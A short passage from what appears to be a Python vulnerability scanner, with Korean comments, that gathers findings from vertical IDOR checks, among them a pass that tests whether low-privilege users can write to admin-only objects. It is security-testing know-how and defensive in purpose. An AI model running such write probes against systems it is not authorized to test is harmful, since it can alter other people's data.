                print(f"    [수직 IDOR 1패스] +{len(vf)}건")
            findings.extend(vf)
        # 수직 '쓰기' IDOR(Product Tampering 류) — 저권한이 관리자 전용 객체에 쓰는지(멱등 write-back)
        vw = _vertical_write_pass(profile, base_url, auth, admin, admin_urls, verbose) if allow_writes else []
        if vw:
            if verbose:
                print(f"    [수직 쓰기IDOR 1패스] +{len(vw)}건")
            findings.extend(vw)

    if verbose:
        print(f"\n[멀티에이전트] 취약 판정 {len(findings)}건 (7b dig {dig0 - dig_quota[0]}회 사용)")
    return findings
